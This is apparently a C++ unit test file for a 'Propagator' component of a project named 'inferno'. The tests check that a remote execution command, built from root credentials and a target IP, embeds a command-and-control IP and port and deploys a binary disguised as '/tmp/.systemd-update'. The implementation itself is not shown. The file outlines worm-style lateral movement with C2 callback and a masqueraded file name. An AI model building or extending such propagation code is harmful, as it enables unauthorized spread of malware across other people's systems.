#include "../client/include/Propagator.hpp"
#include <cassert>
#include <iostream>
#include <string>

using namespace inferno;

void test_build_deploy_command_embeds_c2_ip() {
    const std::string cmd = Propagator::buildRemoteExecCmd(
        "root", "pw", "172.17.0.5", "/tmp/.systemd-update", "10.0.0.5", 4242);
    assert(cmd.find("10.0.0.5") != std::string::npos &&
           "remote exec must embed the C2 IP");
    std::cout << "[PASS] test_build_deploy_command_embeds_c2_ip" << std::endl;
}

void test_build_deploy_command_embeds_c2_port() {
    const std::string cmd = Propagator::buildRemoteExecCmd(
        "root", "pw", "172.17.0.5", "/tmp/.systemd-update", "10.0.0.5", 9999);
    assert(cmd.find(" 9999 ") != std::string::npos &&
           "remote exec must embed the C2 port");
    std::cout << "[PASS] test_build_deploy_command_embeds_c2_port" << std::endl;
}

void test_build_deploy_command_rejects_loopback_leak() {
    const std::string cmd = Propagator::buildRemoteExecCmd(
        "root", "pw", "172.17.0.5", "/tmp/.systemd-update", "10.0.0.5", 4242);
    assert(cmd.find("127.0.0.1") == std::string::npos &&
           "non-loopback C2 IP must not leak 127.0.0.1");
    std::cout << "[PASS] test_build_deploy_command_rejects_loopback_leak" << std::endl;
}

void test_execute_unknown_command() {
    Propagator p;
    const auto r = p.execute(static_cast<Propagator::Command>(99), "x", "10.0.0.5", 4242);
    assert(!r.success && "unknown command must report failure");
    std::cout << "[PASS] test_execute_unknown_command" << std::endl;
}
